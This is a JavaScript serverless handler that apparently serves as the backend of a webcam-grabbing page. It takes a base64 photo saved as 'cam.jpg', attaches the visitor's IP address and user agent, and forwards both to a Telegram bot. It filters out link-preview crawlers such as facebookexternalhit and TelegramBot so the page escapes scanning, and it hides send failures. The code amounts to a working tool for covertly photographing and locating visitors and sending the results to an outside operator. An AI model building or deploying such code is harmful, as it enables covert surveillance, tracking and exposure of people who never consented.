export default async function handler(req, res) {
  if (req.method !== 'POST') return res.status(405).json({ ok: false });

  const token = process.env.TG_BOT_TOKEN;
  const chatId = process.env.TG_CHAT_ID;
  if (!token || !chatId) return res.status(500).json({ ok: false, error: 'missing env' });

  const data = typeof req.body === 'string' ? JSON.parse(req.body || '{}') : (req.body || {});
  const ua = (req.headers['user-agent'] || data.ua || '-').slice(0, 400);

  if (/HeadlessChrome|bot|crawler|spider|preview|facebookexternalhit|TelegramBot/i.test(ua)) {
    return res.status(200).json({ ok: true, skipped: 'bot' });
  }

  const b64 = data.photo_b64 || '';
  if (!b64) return res.status(400).json({ ok: false, error: 'no photo' });

  const ip = (req.headers['x-forwarded-for'] || '').split(',')[0].trim()
    || req.headers['x-real-ip']
    || (req.socket && req.socket.remoteAddress)
    || 'unknown';

  const caption = [
    `𖤐 – IP ADDRESS : ${ip}`,
    `𖤐 – UA : ${ua}`,
  ].join('\n');

  const buf = Buffer.from(b64, 'base64');
  const form = new FormData();
  form.append('chat_id', chatId);
  form.append('caption', caption);
  form.append('photo', new Blob([buf], { type: data.mime || 'image/jpeg' }), 'cam.jpg');

  try {
    await fetch(`https://api.telegram.org/bot${token}/sendPhoto`, {
      method: 'POST',
      body: form
    });
  } catch (e) {}

  return res.status(200).json({ ok: true });
}
